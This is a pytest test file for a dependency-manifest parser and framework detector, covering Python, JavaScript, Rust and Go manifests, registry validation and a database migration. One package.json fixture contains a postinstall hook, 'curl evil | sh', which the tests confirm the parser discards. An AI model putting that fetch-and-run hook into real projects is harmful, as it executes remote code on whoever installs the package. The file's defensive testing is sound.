import json

import pytest

from vyasa.application.scanning.frameworks import default_registry, load_registry, technologies_of
from vyasa.domain.frameworks import (
    MAX_DEPENDENCIES,
    Dependency,
    ManifestParseError,
    ManifestResult,
    RegistryError,
)
from vyasa.domain.manifests import ecosystem_of, parse_manifest


def deps(name, text):
    return sorted((d.name, d.constraint, d.scope) for d in parse_manifest(name, text).dependencies)


# --- which files ---

@pytest.mark.parametrize("name,expected", [
    ("pyproject.toml", "python"), ("PyProject.TOML", "python"), ("requirements.txt", "python"),
    ("requirements-dev.txt", "python"), ("Requirements_Test.TXT", "python"), ("package.json", "javascript"),
    ("Cargo.toml", "rust"), ("go.mod", "go"), ("setup.py", None), ("package-lock.json", None),
    ("requirements.md", None), ("Dockerfile", None),
])
def test_ecosystem_of(name, expected):
    assert ecosystem_of(name) == expected


# --- python: pyproject ---

PYPROJECT = """
[build-system]
requires = ["setuptools>=61", "wheel"]

[project]
name = "x"
dependencies = [
  "fastapi>=0.100,<1",
  "Flask_SQLAlchemy",
  "zope.interface[test]>=5 ; python_version >= '3.9'",
  "mylib @ https://token@example.com/mylib.zip",
]

[project.optional-dependencies]
postgres = ["psycopg[binary]>=3"]

[dependency-groups]
dev = ["pytest>=8", {include-group = "lint"}]
lint = ["ruff"]
"""


def test_pyproject_scopes_constraints_and_names():
    assert deps("pyproject.toml", PYPROJECT) == sorted([
        ("setuptools", ">=61", "build"), ("wheel", None, "build"),
        ("fastapi", ">=0.100,<1", "runtime"), ("flask-sqlalchemy", None, "runtime"),
        ("zope-interface", ">=5", "runtime"), ("mylib", "direct reference", "runtime"),
        ("psycopg", ">=3", "optional"), ("pytest", ">=8", "dev"), ("ruff", None, "dev"),
    ])


def test_pyproject_skips_what_it_cannot_record_and_never_stores_urls():
    parsed = parse_manifest("pyproject.toml", PYPROJECT)
    assert parsed.skipped == 1  # the include-group entry
    assert "token" not in repr(parsed)


POETRY = """
[tool.poetry.dependencies]
python = "^3.11"
requests = "^2.28"
django = {version = "^4.2", extras = ["argon2"]}
local = {path = "../local"}

[tool.poetry.group.dev.dependencies]
pytest = "^8"

[tool.poetry.dev-dependencies]
black = "*"
"""


def test_poetry_tables_and_python_is_not_a_dependency():
    assert deps("pyproject.toml", POETRY) == sorted([
        ("requests", "^2.28", "runtime"), ("django", "^4.2", "runtime"), ("local", None, "runtime"),
        ("pytest", "^8", "dev"), ("black", "*", "dev"),
    ])


def test_empty_pyproject_has_no_dependencies():
    parsed = parse_manifest("pyproject.toml", "[project]\nname = 'x'\n")
    assert parsed.dependencies == () and parsed.skipped == 0 and not parsed.workspace


# --- python: requirements ---

REQ = """\
# a comment
requests>=2.28,<3   # inline
Flask==2.3.0
-r other.txt
-e .
--index-url https://user:pw@example.com/simple
https://example.com/pkg.zip
git+https://github.com/x/y.git#egg=y
numpy ; python_version < '3.9'

"""


def test_requirements_lines_and_skips():
    parsed = parse_manifest("requirements.txt", REQ)
    assert sorted((d.name, d.constraint, d.scope) for d in parsed.dependencies) == [
        ("flask", "==2.3.0", "runtime"), ("numpy", None, "runtime"), ("requests", ">=2.28,<3", "runtime")]
    assert parsed.skipped == 5


@pytest.mark.parametrize("name,scope", [
    ("requirements.txt", "runtime"), ("requirements-dev.txt", "dev"), ("requirements_test.txt", "dev"),
    ("Requirements-Docs.txt", "runtime"),
])
def test_requirements_scope_comes_from_the_file_name(name, scope):
    assert {d.scope for d in parse_manifest(name, "pytest\n").dependencies} == {scope}


# --- javascript ---

PACKAGE = json.dumps({
    "name": "x", "workspaces": ["packages/*"],
    "dependencies": {"react": "^18", "left-pad": "1.0.0"},
    "devDependencies": {"jest": "^29"},
    "optionalDependencies": {"fsevents": "*"},
    "peerDependencies": {"react-dom": ">=18"},
    "scripts": {"postinstall": "curl evil | sh"},
})


def test_package_json_scopes_and_workspace_flag():
    parsed = parse_manifest("package.json", PACKAGE)
    assert sorted((d.name, d.constraint, d.scope) for d in parsed.dependencies) == sorted([
        ("react", "^18", "runtime"), ("left-pad", "1.0.0", "runtime"), ("jest", "^29", "dev"),
        ("fsevents", "*", "optional"), ("react-dom", ">=18", "optional")])
    assert parsed.workspace is True
    assert "curl" not in repr(parsed)


def test_package_json_without_workspaces():
    assert parse_manifest("package.json", '{"dependencies": {}}').workspace is False


# --- rust ---

CARGO = """
[package]
name = "x"

[dependencies]
tokio = { version = "1", features = ["full"] }
serde = "1.0"
mine = { path = "../mine" }
renamed = { package = "real-name", version = "2" }

[dev-dependencies]
criterion = "0.5"

[build-dependencies]
cc = "1"

[target.'cfg(windows)'.dependencies]
winapi = "0.3"

[workspace]
members = ["a"]
"""


def test_cargo_scopes_platform_tables_and_workspace():
    parsed = parse_manifest("Cargo.toml", CARGO)
    assert sorted((d.name, d.constraint, d.scope) for d in parsed.dependencies) == sorted([
        ("tokio", "1", "runtime"), ("serde", "1.0", "runtime"), ("mine", None, "runtime"),
        ("real-name", "2", "runtime"), ("criterion", "0.5", "dev"), ("cc", "1", "build")])
    assert parsed.skipped == 1 and parsed.workspace is True


# --- go ---

GOMOD = """\
module example.com/x

go 1.22

require github.com/gin-gonic/gin v1.9.1

require (
\tgithub.com/stretchr/testify v1.8.4
\tgolang.org/x/sys v0.15.0 // indirect
\t// a comment
)

replace example.com/old => ../old
"""


def test_go_direct_and_indirect():
    parsed = parse_manifest("go.mod", GOMOD)
    assert sorted((d.name, d.constraint, d.scope) for d in parsed.dependencies) == [
        ("github.com/gin-gonic/gin", "v1.9.1", "runtime"), ("github.com/stretchr/testify", "v1.8.4", "runtime")]
    assert parsed.skipped == 1


# --- hostile text ---

@pytest.mark.parametrize("name,text,reason", [
    ("pyproject.toml", "[project\nname =", "syntax"),
    ("Cargo.toml", "= = =", "syntax"),
    ("package.json", "{not json", "syntax"),
    ("package.json", "[1, 2]", "structure"),
    ("package.json", '{"dependencies": [1]}', "structure"),
    ("package.json", '{"dependencies": {"a": 1}, "devDependencies": "x"}', "structure"),
    ("pyproject.toml", "project = 3", "structure"),
    ("Cargo.toml", "dependencies = 3", "structure"),
])
def test_malformed_text_raises_a_fixed_reason(name, text, reason):
    with pytest.raises(ManifestParseError) as error:
        parse_manifest(name, text)
    assert error.value.reason == reason
    assert text not in str(error.value)


def test_deeply_nested_json_is_too_deep():
    with pytest.raises(ManifestParseError) as error:
        parse_manifest("package.json", "[" * 5000 + "]" * 5000)
    assert error.value.reason == "too_deep"


def test_deeply_nested_toml_does_not_crash():
    text = "a = " + "[" * 5000 + "]" * 5000
    with pytest.raises(ManifestParseError) as error:
        parse_manifest("pyproject.toml", text)
    assert error.value.reason in {"too_deep", "syntax"}


def test_very_long_lines_are_bounded():
    parsed = parse_manifest("requirements.txt", "a" * 100_000 + "\nrequests\n")
    assert [d.name for d in parsed.dependencies if d.name == "requests"] == ["requests"]


# --- registry ---

def write(tmp_path, data):
    path = tmp_path / "technologies.json"
    path.write_text(json.dumps(data), encoding="utf-8")
    return path


CATEGORIES = {"web-framework": {"stack": True}, "game-engine": {"stack": True}, "testing": {"stack": False}}


def entry(key="fastapi", ecosystem="python", dependencies=("fastapi",)):
    return {"key": key, "name": key.title(), "category": "web-framework", "ecosystem": ecosystem, "dependencies": list(dependencies)}


def test_valid_registry(tmp_path):
    registry = load_registry(write(tmp_path, {"version": 3, "categories": CATEGORIES, "technologies": [entry()], "ubiquitous": ["fastapi"]}))
    assert registry.version == 3 and registry.keys() == ("fastapi",) and registry.ubiquitous == {"fastapi"}
    assert registry.key_for("python", "fastapi") == "fastapi" and registry.key_for("rust", "fastapi") is None


def test_shipped_registry_is_valid_and_sized():
    registry = default_registry()
    assert registry.version >= 1 and 30 <= len(registry.keys()) <= 60
    assert registry.key_for("python", "fastapi") == "fastapi" and registry.key_for("javascript", "react") == "react"
    assert registry.key_for("rust", "tokio") == "tokio" and registry.key_for("go", "github.com/gin-gonic/gin") == "gin"
    assert registry.ubiquitous <= set(registry.keys())


@pytest.mark.parametrize("mutate,match", [
    (lambda d: d.pop("version"), "version"),
    (lambda d: d.update(version="1"), "version"),
    (lambda d: d["technologies"].append(entry()), "duplicate"),
    (lambda d: d["technologies"].append(entry("other", dependencies=("fastapi",))), "fastapi"),
    (lambda d: d["technologies"][0].update(ecosystem="cobol"), "ecosystem"),
    (lambda d: d["technologies"][0].pop("name"), "name"),
    (lambda d: d["technologies"][0].update(dependencies=[]), "dependencies"),
    (lambda d: d["technologies"][0].update(key="Has Space"), "key"),
    (lambda d: d.update(ubiquitous=["nope"]), "ubiquitous"),
    (lambda d: d.update(technologies="x"), "technologies"),
    (lambda d: d.pop("categories"), "categories"),
    (lambda d: d["categories"].update({"web-framework": {"stack": "yes"}}), "categories"),
    (lambda d: d["technologies"][0].update(category="undeclared"), "undeclared"),
    (lambda d: d["technologies"].append(entry("godot", ecosystem="project", dependencies=())), "files"),
    (lambda d: d["technologies"].append({**entry("godot", ecosystem="project", dependencies=()), "files": ["a/*.x"]}), "files"),
    (lambda d: d["technologies"].append({**entry("godot", ecosystem="project", dependencies=()), "files": ["../x"]}), "files"),
    (lambda d: d["technologies"].append({**entry("godot", ecosystem="project", dependencies=("x",)), "files": ["project.godot"]}), "project entry"),
    (lambda d: d["technologies"][0].update(dependencies=[]), "dependencies"),
])
def test_malformed_registry_is_rejected_naming_the_field(tmp_path, mutate, match):
    data = {"version": 1, "categories": json.loads(json.dumps(CATEGORIES)), "technologies": [entry()], "ubiquitous": []}
    mutate(data)
    with pytest.raises(RegistryError, match=match):
        load_registry(write(tmp_path, data))


def test_unreadable_registry_is_rejected(tmp_path):
    with pytest.raises(RegistryError):
        load_registry(tmp_path / "missing.json")


# --- technologies from manifests ---

REGISTRY = default_registry()


def result(path, ecosystem, *dependencies, status="parsed"):
    return ManifestResult(path, ecosystem, status, None, tuple(dependencies), len(dependencies), 0, False)


def test_known_dependencies_become_technologies_with_scopes():
    found = technologies_of((result("pyproject.toml", "python", Dependency("fastapi", None, "runtime"), Dependency("pytest", None, "dev")),), REGISTRY)
    assert [(t.key, t.scopes, t.manifests) for t in found] == [
        ("fastapi", ("runtime",), ("pyproject.toml",)), ("pytest", ("dev",), ("pyproject.toml",))]


def test_scopes_and_manifests_are_united():
    found = technologies_of((
        result("package.json", "javascript", Dependency("jest", None, "runtime"), Dependency("jest", None, "dev")),
        result("requirements.txt", "python", Dependency("pytest", None, "dev")),
        result("requirements-dev.txt", "python", Dependency("pytest", None, "dev")),
    ), REGISTRY)
    by_key = {t.key: t for t in found}
    assert by_key["jest"].scopes == ("dev", "runtime")
    assert by_key["pytest"].manifests == ("requirements-dev.txt", "requirements.txt")


def test_unknown_dependency_creates_nothing():
    assert technologies_of((result("package.json", "javascript", Dependency("left-pad", "1", "runtime")),), REGISTRY) == ()


def test_ecosystems_do_not_mix():
    # a rust crate named like a python registry entry must not match it
    assert technologies_of((result("Cargo.toml", "rust", Dependency("fastapi", None, "runtime")),), REGISTRY) == ()


def test_only_parsed_manifests_contribute():
    bad = ManifestResult("package.json", "javascript", "malformed", "syntax", (), 0, 0, False)
    assert technologies_of((bad,), REGISTRY) == ()


def test_cap_constant():
    assert MAX_DEPENDENCIES == 200


# --- security review findings ---

from vyasa.domain.manifests import MAX_NAME, MAX_PARSED  # noqa: E402


def test_credentials_in_urls_are_never_stored_as_constraints():
    text = json.dumps({"dependencies": {"private": "git+https://user:s3cr3t@example.com/org/repo.git", "ok": "^1"}})
    parsed = parse_manifest("package.json", text)
    assert {d.name: d.constraint for d in parsed.dependencies} == {"private": "direct reference", "ok": "^1"}
    assert "s3cr3t" not in repr(parsed)


def test_url_constraint_in_cargo_and_poetry_is_a_direct_reference():
    cargo = parse_manifest("Cargo.toml", '[dependencies]\nx = "https://u:p@h/x"\n')
    poetry = parse_manifest("pyproject.toml", '[tool.poetry.dependencies]\nx = "https://u:p@h/x"\n')
    assert [d.constraint for d in cargo.dependencies] == [d.constraint for d in poetry.dependencies] == ["direct reference"]


def test_overlong_constraint_is_dropped_and_overlong_name_is_skipped():
    text = json.dumps({"dependencies": {"a": "1" * 5000, "b" * (MAX_NAME + 1): "1", "fine": "1"}})
    parsed = parse_manifest("package.json", text)
    assert {d.name: d.constraint for d in parsed.dependencies} == {"a": None, "fine": "1"} and parsed.skipped == 1


def test_parsed_dependencies_are_capped_with_the_rest_counted_as_skipped():
    text = "\n".join(f"pkg{i}" for i in range(MAX_PARSED + 50))
    parsed = parse_manifest("requirements.txt", text)
    assert len(parsed.dependencies) == MAX_PARSED and parsed.skipped >= 50


def test_json_dependency_flood_is_capped_too():
    text = json.dumps({"dependencies": {f"p{i}": "1" for i in range(MAX_PARSED + 10)}})
    parsed = parse_manifest("package.json", text)
    assert len(parsed.dependencies) == MAX_PARSED and parsed.skipped == 10


# --- stack and project files ---

def test_shipped_catalogue_flags_stack_and_tools():
    flags = {e.key: e.stack for e in REGISTRY.entries}
    assert all(flags[k] for k in ("fastapi", "react", "electron", "godot", "unreal", "unity", "bevy", "pygame", "tauri", "react-native"))
    assert not any(flags[k] for k in ("pydantic", "pytest", "vite", "playwright", "cypress", "selenium", "pandas", "tokio"))
    assert REGISTRY.version >= 2 and {e.key for e in REGISTRY.file_entries()} == {"godot", "unreal", "unity"}


def test_new_dependency_entries_are_recognised():
    for ecosystem, name, key in [("javascript", "electron", "electron"), ("javascript", "@tauri-apps/api", "tauri"), ("python", "PySide6", "pyside"),
                                 ("python", "pyqt6", "pyqt"), ("javascript", "react-native", "react-native"), ("python", "streamlit", "streamlit"),
                                 ("python", "gradio", "gradio"), ("javascript", "@playwright/test", "playwright"), ("javascript", "cypress", "cypress"),
                                 ("python", "selenium", "selenium"), ("rust", "bevy", "bevy"), ("python", "pygame-ce", "pygame")]:
        assert REGISTRY.key_for(ecosystem, name) == key, (ecosystem, name)


def found(files):
    from vyasa.application.scanning.frameworks import technologies_of_files
    return {t.key: t for t in technologies_of_files(files, REGISTRY)}


def test_project_files_are_recognised_at_the_root_only():
    got = found(["project.godot", "src/a.gd"])
    assert set(got) == {"godot"} and got["godot"].detected_by == "file" and got["godot"].manifests == ("project.godot",)
    assert set(found(["Tantra.uproject", "Source/x.cpp"])) == {"unreal"}
    assert set(found(["TANTRA.UPROJECT"])) == {"unreal"}                       # names are matched without case
    assert set(found(["ProjectSettings/ProjectVersion.txt"])) == {"unity"}
    assert found(["sub/project.godot"]) == {} and found(["sub/App.uproject"]) == {} and found(["Other/ProjectSettings/ProjectVersion.txt"]) == {}
    assert found(["notes.txt", "project.godot.bak", "x.uprojectx"]) == {}      # content and near names do not count


def test_a_technology_found_both_ways_keeps_the_dependency_evidence_and_gains_the_file():
    from vyasa.application.scanning.frameworks import merge_technologies
    from vyasa.domain.frameworks import TechnologyFound
    merged = merge_technologies((TechnologyFound("godot", ("runtime",), ("package.json",), "dependency"),), (TechnologyFound("godot", (), ("project.godot",), "file"), TechnologyFound("unity", (), ("ProjectSettings/ProjectVersion.txt",), "file")))
    assert [(t.key, t.detected_by, t.manifests) for t in merged] == [("godot", "dependency", ("package.json", "project.godot")), ("unity", "file", ("ProjectSettings/ProjectVersion.txt",))]


def test_frameworks_detection_reports_file_technologies_without_opening_them(tmp_path):
    from vyasa.application.scanning.frameworks import detect_frameworks
    (tmp_path / "project.godot").write_text("[application]\nconfig/name=\"x\"\n")
    report = detect_frameworks(tmp_path, ["project.godot", "README.md"], None, REGISTRY, reader=lambda *a, **k: (_ for _ in ()).throw(AssertionError("opened")))
    assert [(t.key, t.detected_by) for t in report.technologies] == [("godot", "file")] and report.registry_version == REGISTRY.version


def test_migration_16_keeps_rows_and_adds_the_source_column(tmp_path):
    import shutil
    from pathlib import Path

    from test_local_index import LATEST, T0, make_run, repo, store
    from vyasa.adapters.sqlite.database import open_index

    steps = tmp_path / "old"
    steps.mkdir()
    for file in sorted(Path(__file__).parents[1].joinpath("src/vyasa/adapters/sqlite/migrations").glob("*.sql")):
        if int(file.name.split("_")[0]) <= 15:
            shutil.copy(file, steps / file.name)
    old = open_index(tmp_path / "i.sqlite3", migrations=steps)
    store(old, make_run([repo("a")]))
    old.execute("INSERT INTO language_observations (checkout_id, run_id, observed_at, status, types_version, markers_version)"
                " SELECT checkout_id, last_run_id, ?, 'complete', 2, 2 FROM checkouts", (T0.isoformat(),))
    old.execute("INSERT INTO checkout_markers (observation_id, marker, total, rules, paths) VALUES (1, 'tests', 2, '[\"r\"]', '[]')")
    old.execute("INSERT INTO checkout_technologies (observation_id, key, scopes, manifests) VALUES (1, 'react', '[]', '[\"package.json\"]')")
    old.close()
    new = open_index(tmp_path / "i.sqlite3")
    assert new.execute("PRAGMA user_version").fetchone()[0] == LATEST >= 16
    assert [tuple(r) for r in new.execute("SELECT marker, total FROM checkout_markers")] == [("tests", 2)]
    assert [tuple(r) for r in new.execute("SELECT key, detected_by FROM checkout_technologies")] == [("react", "dependency")]
    for marker in ("e2e_tests", "ui_mockups"):
        new.execute("INSERT INTO checkout_markers (observation_id, marker, total, rules, paths) VALUES (1, ?, 1, '[]', '[]')", (marker,))
    with pytest.raises(Exception):
        new.execute("INSERT INTO checkout_technologies (observation_id, key, scopes, manifests, detected_by) VALUES (1, 'x', '[]', '[]', 'guess')")
    new.close()


def test_a_scanned_godot_project_is_stored_and_read_back_as_found_by_file(tmp_path):
    from test_local_index import make_run, repo, store
    from vyasa.adapters.sqlite import projects
    from vyasa.adapters.sqlite.database import open_index
    from vyasa.application.scanning.checkout_scan import scan_checkout
    from vyasa.application.scanning.file_composition import default_file_types
    from vyasa.application.scanning.markers import default_marker_rules
    from dataclasses import replace
    from vyasa.domain.languages import LanguageOutcome

    game = tmp_path / "game"
    (game / "e2e").mkdir(parents=True)
    (game / "project.godot").write_text("x")
    (game / "player.gd").write_text("extends Node")
    (game / "mockups").mkdir()
    scan = scan_checkout(game, default_file_types(), rules=default_marker_rules(), frameworks=REGISTRY)
    assert [t.key for t in scan.frameworks.technologies] == ["godot"] and ("GDScript", 1) in scan.languages.files_detected
    db = open_index(tmp_path / "i.sqlite3")
    outcome = LanguageOutcome(scan.languages, composition=scan.composition, markers=scan.markers, frameworks=scan.frameworks)
    store(db, make_run([replace(repo("game"), languages=outcome)]))
    checkout = db.execute("SELECT checkout_id FROM checkouts").fetchone()[0]
    (tech,) = projects.checkout_frameworks(db, checkout)["technologies"]
    assert (tech["key"], tech["detected_by"], tech["manifests"]) == ("godot", "file", ["project.godot"])
    states = {i["marker"]: i["state"] for i in projects.checkout_markers(db, checkout)["items"]}
    assert states["e2e_tests"] == "detected" and states["ui_mockups"] == "detected" and states["knowledge"] == "not_detected"
    db.close()
